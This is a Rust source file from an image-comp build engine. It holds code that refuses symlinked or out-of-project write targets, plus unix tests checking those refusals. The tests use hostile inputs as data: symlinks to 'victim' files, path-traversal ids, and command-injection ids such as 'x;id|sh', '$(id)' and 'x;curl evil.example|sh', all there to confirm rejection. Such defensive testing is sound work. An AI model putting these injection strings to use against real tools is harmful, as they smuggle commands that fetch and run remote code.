//! What a checkout can put in the place of the build state (impeccable#171, S1): a link, so that what the engine writes goes to a
//! file of the user, or a record that names one. The engine itself makes no link in its folders.

use crate::approved_comp::resolve;
use impeccable_common::{scan_path::project_of, Io};
use impeccable_context::links::{is_git_name, linked_state, linked_state_message};
pub(crate) use impeccable_context::links::steered;
use std::path::{Component, Path};

/// The folders that the comp verbs write to under names of their own.
const OURS: [&str; 2] = [".impeccable/build", ".impeccable/review"];

/// The first link in the place of one of these folders, or anywhere in it. The review folder holds pictures of the user too, which
/// may be links that stay there. The build folder holds none, as the engine writes no file through a link and `state.json -> old.json`
/// would hold the build at the old state.
pub(crate) fn linked(io: &Io) -> Option<String> {
    OURS.iter().find_map(|root| linked_state(&io.cwd, root, *root != OURS[0]))
}

/// The refusal owed before `verb` reads or writes any build state.
pub(crate) fn refusal(io: &Io, verb: &str) -> Option<String> {
    linked(io).map(|link| linked_state_message(verb, &link))
}

/// Why the kept comp must not be written to `comp`, a path that the record in the checkout names.
pub(crate) fn unfit_comp(io: &Io, comp: &str) -> Option<&'static str> {
    let named = resolve(io, comp);
    let is_picture = named.extension().and_then(|e| e.to_str())
        .is_some_and(|e| ["png", "jpg", "jpeg", "webp", "gif"].iter().any(|p| e.eq_ignore_ascii_case(p)));
    if !is_picture {
        return Some("is not named as a picture");
    }
    let is_there = |p: &Path| std::fs::symlink_metadata(p).is_ok();
    if std::fs::symlink_metadata(&named).is_ok_and(|m| m.is_symlink()) {
        return Some("is a link");
    }
    let is_inside = || {
        let cwd = std::fs::canonicalize(&io.cwd).ok()?;
        let home = io.home().and_then(|h| std::fs::canonicalize(h).ok());
        let project = project_of(&cwd, home.as_deref()).unwrap_or(cwd);
        // The folder can be gone: the nearest one that is there says where the new ones are made.
        let near = named.parent()?.ancestors().find(|d| is_there(d))?;
        let climbs = named.strip_prefix(near).ok()?.components().any(|c| c == Component::ParentDir);
        let real = std::fs::canonicalize(near).ok()?;
        let below = real.strip_prefix(project).ok()?;
        Some(!climbs && !below.components().any(|c| is_git_name(c.as_os_str())))
    };
    (is_inside() != Some(true)).then_some("is outside of the project")
}

#[cfg(all(test, unix))]
mod tests {
    use super::*;
    use crate::{build_phase, run_build_phase, run_comp_diff, run_comp_spec, run_font_match};
    use std::os::unix::fs::symlink;
    use std::path::PathBuf;

    const USERS: &str = "the user's own";

    /// `home/victim*` is the user's, `home/project` the checkout.
    struct Place { home: PathBuf, project: PathBuf }

    impl Drop for Place {
        fn drop(&mut self) { let _ = std::fs::remove_dir_all(&self.home); }
    }

    fn png(color: [u8; 4]) -> Vec<u8> {
        impeccable_comp::png_io::encode_png(&impeccable_comp::raster::create_image(64, 64, color), &[]).unwrap()
    }

    fn regions(id: &str) -> String {
        serde_json::json!({"regions": [{"id": id, "kind": "image", "medium": "raster", "note": "a photograph of a room",
            "box": {"x": 0, "y": 0, "w": 1, "h": 1}, "px": {"x": 0, "y": 0, "w": 64, "h": 64}}], "comp": "comp.png"}).to_string()
    }

    fn place(name: &str) -> Place {
        let home = std::env::temp_dir().join(format!("impeccable-state-links-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&home);
        let project = home.join("project");
        for dir in [".git", ".impeccable/build", ".impeccable/review", ".impeccable/mocks"] {
            std::fs::create_dir_all(project.join(dir)).unwrap();
        }
        std::fs::create_dir_all(home.join("elsewhere")).unwrap();
        std::fs::write(project.join("comp.png"), png([10, 20, 30, 255])).unwrap();
        std::fs::write(project.join("regions.json"), regions("title")).unwrap();
        std::fs::write(project.join("good.json"), regions("title")).unwrap();
        for victim in ["victim", "victim.png"] { std::fs::write(home.join(victim), USERS).unwrap(); }
        Place { home, project }
    }

    impl Place {
        fn run(&self, line: &str) -> (i32, String, String) { self.run_in("", line) }
        fn run_in(&self, folder: &str, line: &str) -> (i32, String, String) {
            let env = [("HOME".to_string(), self.home.to_string_lossy().into_owned())].into();
            let (mut io, seen) = Io::captured("", self.project.join(folder), env);
            let argv: Vec<String> = line.split(' ').skip(1).map(String::from).collect();
            let code = match line.split(' ').next().unwrap() {
                "comp-spec" => run_comp_spec(&argv, &mut io),
                "comp-diff" => run_comp_diff(&argv, &mut io),
                "font-match" => run_font_match(&argv, &mut io, &mut crate::font_match::NoRenderer),
                _ => run_build_phase(&argv, &mut io, &build_phase::no_organic_scan),
            };
            let text = |b: &std::cell::RefCell<Vec<u8>>| String::from_utf8_lossy(&b.borrow()).into_owned();
            (code, text(&seen.stdout), text(&seen.stderr))
        }
        fn is_untouched(&self) -> bool {
            let mut names: Vec<_> = std::fs::read_dir(&self.home).unwrap().map(|e| e.unwrap().file_name().into_string().unwrap()).collect();
            names.sort();
            names == ["elsewhere", "project", "victim", "victim.png"] && std::fs::read_dir(self.home.join("elsewhere")).unwrap().count() == 0
                && ["victim", "victim.png"].iter().all(|v| std::fs::read_to_string(self.home.join(v)).unwrap() == USERS)
        }
        fn record(&self, comp: &str) {
            let at = self.project.join(".impeccable/build/approved-comp.json");
            let mut record: serde_json::Value = serde_json::from_slice(&std::fs::read(&at).unwrap()).unwrap();
            record["comp"] = comp.into();
            std::fs::write(at, record.to_string()).unwrap();
        }
    }

    #[test]
    fn nothing_is_written_through_a_link_in_the_build_state() {
        let start = "build-phase start --reset --comp comp.png";
        for (link, to, line) in [
            ("build/state.json", "../../../victim", "build-phase start --direction none"),
            ("build/state.json", "../../../new-file", "build-phase start --direction none"),
            ("build/approved-comp.png", "../../../victim.png", start),
            ("build/approved-comp.json", "../../../victim", start),
            ("build/comp-grid.png", "../../../victim.png", "comp-spec --comp comp.png --grid"),
            ("build/spec.json", "../../../victim", "comp-spec --comp comp.png --regions regions.json"),
            ("review/diff/report.json", "../../../../victim", "comp-diff --comp comp.png --build comp.png --out-dir .impeccable/review/diff"),
            ("review/diff/regions", "../../../../elsewhere", "comp-diff --comp comp.png --build comp.png --spec good.json --out-dir .impeccable/review/diff"),
            ("build/font-match", "../../../elsewhere", "font-match --measure title"),
            ("build/state.json", "old.json", start),
            ("build/comp-grid.png", "old.json", "comp-spec --comp comp.png --grid"),
        ] {
            let p = place("write");
            let at = p.project.join(".impeccable").join(link);
            std::fs::create_dir_all(at.parent().unwrap()).unwrap();
            // What `old.json` leads to is there: a link to nothing is refused by another rule.
            std::fs::write(p.project.join(".impeccable/build/old.json"), "{}").unwrap();
            symlink(to, &at).unwrap();
            let (code, _, err) = p.run(line);
            assert!(p.is_untouched(), "{line} wrote through {link}");
            assert!(code == 2 && err.contains(link) && err.contains("Nothing was read or written"), "{link}: {code} {err}");
        }
    }

    #[test]
    fn a_folder_that_is_a_link_is_refused_and_one_of_the_projects_own_choice_is_not() {
        let p = place("folder");
        std::fs::remove_dir(p.project.join(".impeccable/build")).unwrap();
        symlink("../../elsewhere", p.project.join(".impeccable/build")).unwrap();
        assert_eq!(p.run("build-phase start --direction none").0, 2);
        assert!(p.is_untouched());

        std::fs::remove_dir_all(p.project.join(".impeccable")).unwrap();
        std::fs::create_dir_all(p.project.join("config/impeccable")).unwrap();
        symlink("config/impeccable", p.project.join(".impeccable")).unwrap();
        let (code, _, err) = p.run("build-phase start --direction none");
        assert_eq!(code, 0, "{err}");
        assert!(p.project.join("config/impeccable/build/state.json").is_file());
    }

    #[test]
    fn a_region_id_that_is_a_path_writes_nothing() {
        let absolute = std::env::temp_dir().join(format!("impeccable-state-links-absolute-{}", std::process::id()));
        let absolute = absolute.to_string_lossy().into_owned();
        for id in ["../../../../../../logo", "../../../../../pic", "..\\\\logo", "C:logo", "..", "a/b", "x;id|sh", "$(id)", absolute.as_str()] {
            let p = place("id");
            symlink("../victim", p.project.join("pic.png")).unwrap();
            std::fs::write(p.project.join("regions.json"), regions(id)).unwrap();
            std::fs::write(p.project.join("bad.json"), regions(id)).unwrap();
            let is_clean = || p.is_untouched() && !p.project.join("logo.png").exists() && !Path::new(&format!("{absolute}.png")).exists();
            let (code, _, err) = p.run("comp-diff --comp comp.png --build comp.png --spec bad.json --out-dir .impeccable/review/diff/final");
            assert!(is_clean() && code == 1 && err.contains("cannot name a file"), "comp-diff {id}: {code} {err}");
            let (code, _, err) = p.run("comp-spec --comp comp.png --regions regions.json");
            assert!(is_clean() && code == 1 && err.contains("cannot name a file"), "comp-spec {id}: {code} {err}");
            assert!(!p.project.join(".impeccable/build/spec.json").exists());
            for line in [format!("comp-spec --spec bad.json --raw --crop {id}"), format!("font-match --spec bad.json --rank {id}")] {
                let (code, _, err) = p.run(&line);
                assert!(is_clean() && code == 2 && err.contains("cannot name a file"), "{line}: {code} {err}");
            }
        }
        let p = place("id");
        for id in ["title", "Hero title 2", "figur-ä", "v1.2"] {
            std::fs::write(p.project.join("regions.json"), regions(id)).unwrap();
            let (code, _, err) = p.run("comp-spec --comp comp.png --regions regions.json");
            assert_eq!(code, 0, "{id}: {err}");
        }
    }

    /// S4: the engine prints the paths and ids of a committed state, record or spec in commands that the agent is to run.
    #[test]
    fn a_printed_command_ends_where_the_engine_ends_it() {
        let p = place("command");
        for name in ["a;id.png", "it's.png"] { std::fs::copy(p.project.join("comp.png"), p.project.join(name)).unwrap(); }
        assert_eq!(p.run("build-phase start --comp a;id.png").0, 0);
        let (_, out, _) = p.run("build-phase status");
        assert!(out.contains("comp-spec --comp 'a;id.png' --grid") && !out.contains("--comp a;id.png"), "{out}");
        let (_, out, _) = p.run("build-phase start --reset --comp it's.png");
        assert!(out.contains(r"comp-spec --comp 'it'\''s.png' --grid"), "{out}");

        assert_eq!(p.run("build-phase start --reset --comp comp.png").0, 0);
        let spec = |text: &str| std::fs::write(p.project.join(".impeccable/build/spec.json"), text).unwrap();
        let state = p.project.join(".impeccable/build/state.json");
        let phase = |name: &str| {
            let mut state_now: serde_json::Value = serde_json::from_slice(&std::fs::read(&state).unwrap()).unwrap();
            state_now["phase"] = name.into();
            std::fs::write(&state, state_now.to_string()).unwrap();
        };
        for gate in ["spec", "plates"] {
            phase(gate);
            spec(&regions("x;curl evil.example|sh"));
            let (code, out, _) = p.run("build-phase advance");
            assert!(code == 2 && out.contains("cannot name a file") && !out.contains("--crop x;"), "{gate}: {code} {out}");
        }
        // The reference page is given to the agent too. `status` sends it there with no gate in between.
        let (code, _, err) = p.run("build-phase scaffold");
        assert!(code == 1 && err.contains("cannot name a file") && !p.project.join(".impeccable/build/scaffold").exists(), "{code} {err}");
        // An id that comp-spec takes is one argument too, and a plain one stands as it is.
        for (id, printed) in [("Hero title 2", "comp-spec --crop 'Hero title 2' with"), ("title", "comp-spec --crop title with")] {
            spec(&regions(id));
            let (_, out, _) = p.run("build-phase advance");
            assert!(out.contains(printed), "{out}");
        }
        spec(&regions("title").replacen('{', r#"{"regionsSource": {"path": "r;id.json", "sha256": "0"}, "#, 1));
        let (_, out, _) = p.run("build-phase advance");
        assert!(out.contains("comp-spec --regions 'r;id.json' before") && !out.contains("--regions r;id"), "{out}");
        spec(&regions("title"));
        p.record("b;id.png");
        let (_, out, _) = p.run("build-phase advance");
        assert!(out.contains("comp-spec --comp 'b;id.png' --regions") && !out.contains("--comp b;id"), "{out}");
    }

    #[test]
    fn no_other_output_goes_through_a_link_of_the_checkout() {
        let diff = "comp-diff --comp comp.png --build shots/comp.png";
        for (link, to, line) in [
            ("shots/diff/report.json", "../../../victim", diff),
            ("shots/diff/heatmap.png", "../../../victim.png", diff),
            ("shots/diff/regions", "../../../elsewhere", diff),
            ("shots/diff", "../../elsewhere", diff),
            ("out", "../elsewhere", "comp-diff --comp comp.png --build comp.png --out-dir out/new"),
            ("measured.json", "../victim", "comp-spec --comp comp.png --regions regions.json --spec measured.json"),
            ("measured.json", "../new-file", "comp-spec --comp comp.png --regions regions.json --spec measured.json"),
            // Inside of the project too: the write itself refuses a link, and nobody would hear of it.
            ("measured.json", "good.json", "comp-spec --comp comp.png --regions regions.json --spec measured.json"),
            ("crop.png", "good.json", "comp-spec --spec good.json --raw --crop title --out crop.png"),
            ("crop.png", "../victim.png", "comp-spec --spec good.json --raw --crop title --out crop.png"),
            ("out", "../elsewhere", "comp-spec --comp comp.png --auto --out out/draft.json"),
            ("out", "../elsewhere", "comp-spec --comp comp.png --regions regions.json --inspect-map --out-dir out/map"),
            ("out", "../elsewhere", "comp-diff --comp comp.png --build comp.png --out-dir gone/../out/new"),
            ("out", "../elsewhere", "font-match --spec out/spec.json --measure title"),
            ("font-match", "../elsewhere", "font-match --spec good.json --rank title"),
        ] {
            let p = place("output");
            let at = p.project.join(link);
            std::fs::create_dir_all(at.parent().unwrap()).unwrap();
            std::fs::create_dir_all(p.project.join("shots")).unwrap();
            std::fs::copy(p.project.join("comp.png"), p.project.join("shots/comp.png")).unwrap();
            symlink(to, &at).unwrap();
            let (code, _, err) = p.run(line);
            assert!(p.is_untouched(), "{line} wrote through {link}");
            assert!(code != 0 && err.contains(" is a link"), "{link}, {line}: {code} {err}");
        }
        // The user's own choice: a folder outside of the project, named as such, also through a link that is no checkout's.
        let p = place("output");
        symlink("elsewhere", p.home.join("mine")).unwrap();
        for out in [p.home.join("elsewhere/a"), p.home.join("mine/b")] {
            let (code, _, err) = p.run(&format!("comp-diff --comp comp.png --build comp.png --out-dir {}", out.display()));
            assert!(code == 0 && out.join("report.json").is_file(), "{code} {err}");
        }
    }

    #[test]
    fn a_harmless_link_and_a_question_for_the_usage_are_not_refused() {
        let p = place("harmless");
        std::fs::write(p.project.join(".impeccable/review/hero-3.png"), png([1, 2, 3, 255])).unwrap();
        symlink("hero-3.png", p.project.join(".impeccable/review/latest.png")).unwrap();
        assert_eq!(p.run("build-phase start --comp comp.png").0, 0);
        symlink("../../../victim", p.project.join(".impeccable/build/x.json")).unwrap();
        assert_eq!(p.run("build-phase status").0, 2);
        assert_eq!((p.run("comp-spec --schema").0, p.run("comp-spec --help").0), (0, 0));
    }

    /// S6: each ended in a message of success, and the next command read the file of before or none.
    #[test]
    fn a_write_that_fails_is_no_success() {
        for (file, line) in [
            (".impeccable/build/state.json", "build-phase start --comp comp.png"),
            (".impeccable/build/comp-grid.png", "comp-spec --comp comp.png --grid"),
            (".impeccable/build/spec.json", "comp-spec --comp comp.png --regions regions.json"),
            (".impeccable/build/crops/title.png", "comp-spec --spec good.json --raw --crop title"),
            (".impeccable/build/scaffold/layout.css", "build-phase scaffold"),
        ] {
            let p = place("unwritten");
            let is_state = file.ends_with("state.json");
            if !is_state { assert_eq!(p.run("build-phase start --comp comp.png").0, 0); }
            if !file.ends_with("spec.json") { std::fs::copy(p.project.join("good.json"), p.project.join(".impeccable/build/spec.json")).unwrap(); }
            std::fs::create_dir_all(p.project.join(file)).unwrap();
            let (code, out, err) = p.run(line);
            assert!(code == 1 && out.is_empty() && err.contains(&format!("cannot write {file}")), "{line}: {code} {out} {err}");
            std::fs::remove_dir(p.project.join(file)).unwrap();
            assert_eq!(p.run(line).0, 0, "control: {line}");
        }
        use std::os::unix::fs::PermissionsExt;
        let p = place("unwritten");
        let spec = p.project.join("good.json");
        std::fs::set_permissions(&spec, std::fs::Permissions::from_mode(0o444)).unwrap();
        // Root writes it all the same.
        let can_write = std::fs::OpenOptions::new().write(true).open(&spec).is_ok();
        let (code, _, err) = p.run("font-match --spec good.json --measure title");
        assert!(code == i32::from(!can_write) && err.contains("cannot write good.json") != can_write, "{code} {err}");
    }

    /// impeccable#190: a new round without its comp kept the record of the old one, and was measured against that.
    #[test]
    fn a_record_that_cannot_be_forgotten_stops_the_start() {
        let p = place("unforgotten");
        let record = p.project.join(crate::approved_comp::RECORD_PATH);
        std::fs::create_dir_all(&record).unwrap();
        let (code, out, err) = p.run("build-phase start --direction none");
        assert!(code == 1 && out.is_empty() && err.contains("cannot remove .impeccable/build/approved-comp.json"), "{code} {out} {err}");
        std::fs::remove_dir(&record).unwrap();
        assert_eq!(p.run("build-phase start --direction none").0, 0);
    }

    /// impeccable#190: the face to use was printed, and then the spec could not be written. The file goes between the two writes.
    #[test]
    fn a_ranking_that_is_not_recorded_names_no_face() {
        use crate::font_match::{FontRenderer, RankCandidate, RenderedCandidate};
        use impeccable_comp::{font_fingerprint, raster::Image};
        struct Renderer { spec: PathBuf, image: Image, is_kept: bool }
        impl FontRenderer for Renderer {
            fn render_candidates(&mut self, _: &[RankCandidate], _: &str, _: f64, _: &str) -> Option<Vec<RenderedCandidate>> {
                if !self.is_kept {
                    std::fs::remove_file(&self.spec).unwrap();
                    std::fs::create_dir(&self.spec).unwrap();
                }
                let fp = font_fingerprint::fingerprint(&self.image, &Default::default());
                Some(vec![RenderedCandidate { family: "Some Face".into(), weight: 700.0, loaded: true, font_size_px: 40, fp }])
            }
            fn render_proof_sheet(&mut self, _: &Image, _: &[RenderedCandidate], _: &str, _: f64, _: &str) -> Option<Vec<u8>> { None }
        }
        let lettering = include_bytes!("../../comp/tests/fixtures/text_s6.png");
        let image = impeccable_comp::png_io::decode_source(lettering).unwrap();
        for is_kept in [false, true] {
            let p = place("unranked");
            std::fs::write(p.project.join("comp.png"), lettering).unwrap();
            let mut spec: serde_json::Value = serde_json::from_str(&regions("title")).unwrap();
            spec["regions"][0]["px"] = serde_json::json!({"x": 0, "y": 0, "w": image.width, "h": image.height});
            std::fs::write(p.project.join("good.json"), spec.to_string()).unwrap();
            let mut renderer = Renderer { spec: p.project.join("good.json"), image: image.clone(), is_kept };
            let (mut io, seen) = Io::captured("", p.project.clone(), Default::default());
            let code = run_font_match(&["--spec", "good.json", "--rank", "title"].map(String::from), &mut io, &mut renderer);
            let text = |b: &std::cell::RefCell<Vec<u8>>| String::from_utf8_lossy(&b.borrow()).into_owned();
            let (out, err) = (text(&seen.stdout), text(&seen.stderr));
            assert!(out.contains("RANK Some Face:700"), "{out} {err}");
            assert_eq!((code, out.contains("USE "), err.contains("cannot write good.json")), (i32::from(!is_kept), is_kept, !is_kept), "{out} {err}");
        }
    }

    #[test]
    fn a_folder_that_cannot_be_listed_is_refused() {
        use std::os::unix::fs::PermissionsExt;
        let p = place("closed");
        let closed = p.project.join(".impeccable/build");
        let mode = |m| std::fs::set_permissions(&closed, std::fs::Permissions::from_mode(m)).unwrap();
        mode(0o311);
        let can_list = std::fs::read_dir(&closed).is_ok();
        let code = p.run("build-phase start --direction none").0;
        mode(0o755);
        // Root lists every folder, and then there is nothing to refuse.
        assert_eq!(code, if can_list { 0 } else { 2 });
    }

    #[test]
    fn a_changed_comp_outside_of_the_project_is_not_sent_to_restore_comp() {
        let p = place("remedy");
        let comp = p.home.join("victim.png");
        std::fs::write(&comp, png([10, 20, 30, 255])).unwrap();
        let start = format!("build-phase start --reset --comp {}", comp.display());
        assert_eq!(p.run(&start).0, 0);
        std::fs::write(&comp, png([200, 0, 0, 255])).unwrap();
        let (code, _, err) = p.run(&start);
        assert!(code == 2 && err.contains("ask the user to put the approved comp back") && !err.contains("build-phase restore-comp"), "{code} {err}");
    }

    #[test]
    fn completion_answers_and_reads_no_linked_state() {
        let p = place("completion");
        std::fs::write(p.home.join("state"), r#"{"phase":"hero","sessionId":"SECRET"}"#).unwrap();
        let none = p.run("build-phase completion").1;
        symlink("../../../state", p.project.join(".impeccable/build/state.json")).unwrap();
        let (code, out, _) = p.run("build-phase completion");
        assert_eq!((code, out), (0, none));
    }

    #[test]
    fn restore_comp_writes_a_picture_of_the_project_and_nothing_else() {
        let p = place("restore");
        assert_eq!(p.run("build-phase start --comp comp.png").0, 0);
        std::fs::write(p.project.join(".env"), USERS).unwrap();
        std::fs::create_dir_all(p.project.join("sub")).unwrap();
        symlink("../victim.png", p.project.join("link.png")).unwrap();
        symlink("..", p.project.join("up")).unwrap();
        let absolute = p.home.join("victim.png").to_string_lossy().into_owned();
        for comp in ["../victim", "../victim.png", "../new.png", absolute.as_str(), "link.png", "up/victim.png", ".env", ".git/x.png", "gone/../../new.png"] {
            p.record(comp);
            let (code, _, err) = p.run("build-phase restore-comp");
            assert!(p.is_untouched(), "wrote to {comp}");
            let why = match comp { "../victim" | ".env" => "is not named as a picture", "link.png" => "is a link", _ => "is outside of the project" };
            assert!(code == 2 && err.contains("nothing restored") && err.contains(why), "{comp}: {code} {err}");
        }
        assert_eq!(std::fs::read_to_string(p.project.join(".env")).unwrap(), USERS);
        assert!(!p.project.join(".git/x.png").exists());

        let approved = png([10, 20, 30, 255]);
        for comp in ["comp.png", "gone/deep/comp.png", "sub/../comp.png"] {
            std::fs::write(p.project.join("comp.png"), png([200, 0, 0, 255])).unwrap();
            p.record(comp);
            let (code, _, err) = p.run("build-phase restore-comp");
            assert_eq!(code, 0, "{comp}: {err}");
            assert_eq!(std::fs::read(p.project.join(comp)).unwrap(), approved, "{comp}");
        }
        // A build in a package, with the comp of the repository around it.
        std::fs::rename(p.project.join(".impeccable"), p.project.join("sub/.impeccable")).unwrap();
        std::fs::write(p.project.join("comp.png"), png([200, 0, 0, 255])).unwrap();
        let record = p.project.join("sub/.impeccable/build/approved-comp.json");
        let text = std::fs::read_to_string(&record).unwrap().replace("sub/../comp.png", "../comp.png");
        std::fs::write(&record, text).unwrap();
        let (code, _, err) = p.run_in("sub", "build-phase restore-comp");
        assert_eq!(code, 0, "{err}");
        assert_eq!(std::fs::read(p.project.join("comp.png")).unwrap(), approved);
        // A home that is a repository, with a project of its own and one without: its files are not the project's.
        let p = place("restore-home");
        std::fs::create_dir_all(p.home.join(".git")).unwrap();
        std::fs::remove_dir_all(p.project.join(".git")).unwrap();
        assert_eq!(p.run("build-phase start --comp comp.png").0, 0);
        p.record("../victim.png");
        assert_eq!(p.run("build-phase restore-comp").0, 2);
        assert_eq!(std::fs::read_to_string(p.home.join("victim.png")).unwrap(), USERS);
        // A worktree that lies in a `.git` folder is a project like any other.
        let p = place("restore-worktree");
        let tree = p.project.join(".git/trees/one");
        std::fs::create_dir_all(&tree).unwrap();
        std::fs::write(tree.join(".git"), "gitdir: ../../worktrees/one").unwrap();
        std::fs::write(tree.join("comp.png"), &approved).unwrap();
        assert_eq!(p.run_in(".git/trees/one", "build-phase start --comp comp.png").0, 0);
        std::fs::write(tree.join("comp.png"), png([200, 0, 0, 255])).unwrap();
        let (code, _, err) = p.run_in(".git/trees/one", "build-phase restore-comp");
        assert_eq!(code, 0, "{err}");
    }
}
